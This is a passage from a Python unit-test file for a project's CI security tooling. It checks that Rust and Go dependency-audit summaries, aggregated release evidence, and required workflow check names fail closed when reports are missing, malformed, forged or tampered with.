            evidence = dependency_reports.rust_summary(
                self.rust_args(root, deny_config=deny, advisory_exceptions=metadata)
            )
            self.assertEqual(evidence["result"], "fail")
            self.assertIn(
                "advisory_exception_review_expired",
                {item["code"] for item in evidence["findings"]},
            )

    def test_rust_missing_tracking_issue_fails_closed(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            missing_tracking = self.advisory_exception()
            del missing_tracking["tracking_issue"]
            deny, metadata = self.write_rust_contract(root, exceptions=[missing_tracking])
            evidence = dependency_reports.rust_summary(
                self.rust_args(root, deny_config=deny, advisory_exceptions=metadata)
            )
            self.assertEqual(evidence["result"], "fail")
            self.assertIn(
                "advisory_exception_metadata_field_missing",
                {item["code"] for item in evidence["findings"]},
            )

    def test_go_summary_counts_actionable_unique_vulnerabilities_from_stream(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            govuln = root / "govuln.jsonl"
            govuln.write_text(
                "\n".join(
                    [
                        json.dumps({"config": {"protocol": "https"}}, indent=2),
                        json.dumps({"osv": {"id": "GO-2026-0000", "affected": []}}),
                        json.dumps({"finding": {"osv": "GO-2026-0001", "trace": [{"package": "example/p"}]}}),
                        json.dumps({"finding": {"osv": "GO-2026-0001", "trace": [{"package": "example/p"}]}}),
                        json.dumps({"finding": {"osv": "GO-2026-0002", "trace": [{"function": "F"}]}}),
                    ]
                ),
                encoding="utf-8",
            )
            modules = root / "modules.json"
            modules.write_text('{"Path":"a"}\n{"Path":"b"}\n', encoding="utf-8")
            args = type(
                "Args",
                (),
                {
                    "mod_status": 0,
                    "test_status": 0,
                    "vet_status": 0,
                    "modules_status": 0,
                    "json_status": 0,
                    "vuln_status": 0,
                    "govulncheck_json": govuln,
                    "modules_json": modules,
                    "head_sha": HEAD_SHA,
                    "go_version": "go1.26.6",
                    "govulncheck_version": "v1.1.4",
                },
            )()
            evidence = dependency_reports.go_summary(args)
            self.assertEqual(evidence["module_count"], 2)
            self.assertEqual(evidence["vulnerability_count"], 2)
            self.assertEqual(evidence["finding_message_count"], 3)

    def test_empty_govulncheck_output_fails_even_with_zero_status(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            govuln = root / "govuln.jsonl"
            govuln.write_text("", encoding="utf-8")
            modules = root / "modules.json"
            modules.write_text('{"Path":"a"}\n', encoding="utf-8")
            args = type(
                "Args",
                (),
                {
                    "mod_status": 0,
                    "test_status": 0,
                    "vet_status": 0,
                    "modules_status": 0,
                    "json_status": 0,
                    "vuln_status": 0,
                    "govulncheck_json": govuln,
                    "modules_json": modules,
                    "head_sha": HEAD_SHA,
                    "go_version": "go1.26.6",
                    "govulncheck_version": "v1.1.4",
                },
            )()
            evidence = dependency_reports.go_summary(args)
            self.assertEqual(evidence["result"], "fail")
            self.assertIn("empty_govulncheck_json", {item["code"] for item in evidence["findings"]})

    def test_nonzero_scanner_status_is_not_normalized(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            govuln = root / "govuln.jsonl"
            govuln.write_text(json.dumps({"config": {}}), encoding="utf-8")
            modules = root / "modules.json"
            modules.write_text('{"Path":"a"}\n', encoding="utf-8")
            args = type(
                "Args",
                (),
                {
                    "mod_status": 0,
                    "test_status": 0,
                    "vet_status": 0,
                    "modules_status": 0,
                    "json_status": 3,
                    "vuln_status": 3,
                    "govulncheck_json": govuln,
                    "modules_json": modules,
                    "head_sha": HEAD_SHA,
                    "go_version": "go1.26.6",
                    "govulncheck_version": "v1.1.4",
                },
            )()
            evidence = dependency_reports.go_summary(args)
            self.assertEqual(evidence["result"], "fail")
            self.assertEqual(evidence["checks"]["govulncheck_gate"], 3)


class AggregateTests(unittest.TestCase):
    def write_clean_reports(self, root: Path, *, head: str = HEAD_SHA, workflow: str = WORKFLOW_SHA) -> None:
        rust_exception = {
            "advisory_id": "RUSTSEC-2024-0429",
            "package": "glib",
            "affected_version": "0.18.5",
            "dependency_path": "p2wlan-tray -> tao -> tray-icon -> libappindicator -> glib",
            "status": "temporary_exception",
            "rationale": "Fixture rationale.",
            "mitigation": "Fixture mitigation.",
            "tracking_issue": 52,
            "review_by": "2099-09-30",
        }
        for filename, component in aggregate_evidence.REQUIRED.items():
            report: dict[str, object] = {
                "schema_version": 2,
                "repository": "yhan-sun/p2wlan",
                "component": component,
                "source_commit": head,
                "head_sha": head,
                "workflow_sha": workflow,
                "tool": "fixture",
                "tools": {"fixture": "1"},
                "tool_versions": {"fixture": "1"},
                "command": ["fixture"],
                "generated_at": "2026-09-02T00:00:00+00:00",
                "result": "pass",
                "failure_category": [],
                "evidence_summary": {"fixture": True},
                "findings": [],
            }
            if component == "rust_dependency_audit":
                report.update(
                    {
                        "checks": {"audit": 0},
                        "vulnerability_counts": {"total": 0},
                        "advisory_exception_count": 1,
                        "advisory_exception_ids": ["RUSTSEC-2024-0429"],
                        "advisory_ignores": [rust_exception],
                    }
                )
            elif component == "go_vulnerability_audit":
                report.update({"checks": {"govulncheck": 0}, "vulnerability_count": 0})
            elif component == "flutter_outdated_triage":
                report.update({"counts": {"blockers": 0}})
            elif component == "flutter_dependency_audit":
                report.update({"outdated_dependency_counts": {"blockers": 0}})
            elif component == "release_asset_verification":
                report.update(
                    {
                        "asset_count": 1,
                        "verified_asset_count": 1,
                        "required_asset_classes": {name: True for name in verify_release_assets.REQUIRED_ASSET_PATTERNS},
                    }
                )
            (root / filename).write_text(json.dumps(report), encoding="utf-8")
        (root / "deny.toml").write_text(
            '[advisories]\nignore = ["RUSTSEC-2024-0429"]\n',
            encoding="utf-8",
        )
        metadata = root / "security" / "advisory-exceptions.json"
        metadata.parent.mkdir(parents=True, exist_ok=True)
        metadata.write_text(
            json.dumps({"exceptions": [rust_exception]}),
            encoding="utf-8",
        )

    def aggregate(self, root: Path, **kwargs: object) -> dict[str, object]:
        return aggregate_evidence.run(
            root,
            HEAD_SHA,
            repository="yhan-sun/p2wlan",
            workflow_sha=WORKFLOW_SHA,
            needs_results=NEEDS_SUCCESS,
            **kwargs,
        )

    def test_all_required_pass_evidence_aggregates(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.write_clean_reports(root)
            evidence = self.aggregate(root)
            self.assertEqual(evidence["result"], "pass")
            self.assertEqual(evidence["product_signing"]["notarization"], "deferred_non_blocking")

    def test_missing_evidence_fails(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            evidence = self.aggregate(root)
            self.assertEqual(evidence["result"], "fail")
            self.assertTrue(any(item["code"] == "evidence_root_empty" for item in evidence["findings"]))

    def test_missing_report_schema_fails(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.write_clean_reports(root)
            (root / "go-summary.json").write_text('{"result":"pass"}\n', encoding="utf-8")
            evidence = self.aggregate(root)
            self.assertTrue(any(item["code"] == "report_schema_field_missing" for item in evidence["findings"]))

    def test_forged_pass_result_fails(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.write_clean_reports(root)
            path = root / "go-summary.json"
            report = json.loads(path.read_text(encoding="utf-8"))
            report["result"] = "pass"
            report["findings"] = [{"code": "scanner_nonzero"}]
            report["failure_category"] = ["scanner_nonzero"]
            path.write_text(json.dumps(report), encoding="utf-8")
            evidence = self.aggregate(root)
            self.assertTrue(any(item["code"] == "report_result_inconsistent" for item in evidence["findings"]))

    def test_forged_empty_rust_advisory_ignores_fails_closed(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.write_clean_reports(root)
            path = root / "rust-summary.json"
            report = json.loads(path.read_text(encoding="utf-8"))
            report["advisory_ignores"] = []
            path.write_text(json.dumps(report), encoding="utf-8")
            evidence = self.aggregate(root)
            self.assertTrue(
                any(item["code"] == "rust_advisory_ignores_mismatch" for item in evidence["findings"])
            )

    def test_source_sha_repository_and_workflow_sha_tampering_fails(self) -> None:
        for field, value, code in (
            ("source_commit", "c" * 40, "evidence_head_mismatch"),
            ("head_sha", "c" * 40, "evidence_head_mismatch"),
            ("repository", "evil/example", "report_repository_mismatch"),
            ("workflow_sha", "d" * 40, "evidence_workflow_sha_mismatch"),
        ):
            with self.subTest(field=field), tempfile.TemporaryDirectory() as tmp:
                root = Path(tmp)
                self.write_clean_reports(root)
                path = root / "rust-summary.json"
                report = json.loads(path.read_text(encoding="utf-8"))
                report[field] = value
                path.write_text(json.dumps(report), encoding="utf-8")
                evidence = self.aggregate(root)
                self.assertTrue(any(item["code"] == code for item in evidence["findings"]))

    def test_extra_unknown_evidence_file_fails(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.write_clean_reports(root)
            (root / "unexpected.json").write_text("{}\n", encoding="utf-8")
            evidence = self.aggregate(root)
            self.assertTrue(any(item["code"] == "unknown_evidence_file" for item in evidence["findings"]))

    def test_corrupt_and_duplicate_reports_fail(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.write_clean_reports(root)
            (root / "flutter-summary.json").write_text("{not json}\n", encoding="utf-8")
            duplicate = root / "nested"
            duplicate.mkdir()
            (duplicate / "flutter-summary.json").write_text("{}\n", encoding="utf-8")
            evidence = self.aggregate(root)
            codes = {item["code"] for item in evidence["findings"]}
            self.assertIn("evidence_file_missing_or_ambiguous", codes)
            self.assertIn("unknown_evidence_file", codes)

    def test_every_non_success_need_result_fails_closed(self) -> None:
        for status in ("failure", "cancelled", "skipped"):
            with self.subTest(status=status), tempfile.TemporaryDirectory() as tmp:
                root = Path(tmp)
                self.write_clean_reports(root)
                needs = dict(NEEDS_SUCCESS)
                needs["go-dependencies"] = status
                evidence = aggregate_evidence.run(
                    root,
                    HEAD_SHA,
                    repository="yhan-sun/p2wlan",
                    workflow_sha=WORKFLOW_SHA,
                    needs_results=needs,
                )
                self.assertTrue(any(item["code"] == "required_job_not_success" for item in evidence["findings"]))

    def test_missing_need_result_fails_closed(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.write_clean_reports(root)
            needs = dict(NEEDS_SUCCESS)
            del needs["release-assets"]
            evidence = aggregate_evidence.run(
                root,
                HEAD_SHA,
                repository="yhan-sun/p2wlan",
                workflow_sha=WORKFLOW_SHA,
                needs_results=needs,
            )
            self.assertTrue(any(item["code"] == "needs_result_missing" for item in evidence["findings"]))


class WorkflowCheckContractTests(unittest.TestCase):
    def write_workflow(self, root: Path, name: str, content: str) -> None:
        path = root / ".github" / "workflows" / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(content, encoding="utf-8")

    def test_repository_required_checks_resolve_to_unique_jobs(self) -> None:
        evidence = workflow_check_contract.run(SECURITY_DIR.parents[1])
        self.assertEqual(evidence["result"], "pass", evidence)

    def test_missing_required_check_fails_closed(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.write_workflow(
                root,
                "contract.yml",
                """name: Contract
jobs:
  producer:
    name: Present
    runs-on: ubuntu-latest
    steps: []
  aggregate:
    name: Aggregate
    runs-on: ubuntu-latest
    steps:
      - run: |
          const requiredNames = ['Missing'];
""",
            )
            evidence = workflow_check_contract.run(root)
            self.assertTrue(
                any(item["code"] == "required_check_missing" for item in evidence["findings"])
            )

    def test_duplicate_required_name_fails_closed(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.write_workflow(
                root,
                "contract.yml",
                """name: Contract
jobs:
  producer:
    name: Present
    runs-on: ubuntu-latest
    steps: []
  aggregate:
    name: Aggregate
    runs-on: ubuntu-latest
    steps:
      - run: |
          const requiredNames = ['Present', 'Present'];
""",
            )
            evidence = workflow_check_contract.run(root)
            self.assertTrue(
                any(item["code"] == "required_check_duplicate" for item in evidence["findings"])
            )

    def test_ambiguous_declared_name_fails_closed(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.write_workflow(
                root,
                "contract.yml",
                """name: Contract
jobs:
  first:
    name: Shared
    runs-on: ubuntu-latest
    steps: []
  second:
    name: Shared
    runs-on: ubuntu-latest
    steps: []
  aggregate:
    name: Aggregate
    runs-on: ubuntu-latest
    steps:
      - run: |
          const requiredNames = ['Shared'];
""",
            )
            evidence = workflow_check_contract.run(root)
            codes = {item["code"] for item in evidence["findings"]}
            self.assertIn("declared_check_ambiguous", codes)
            self.assertIn("required_check_ambiguous", codes)


if __name__ == "__main__":
    unittest.main()
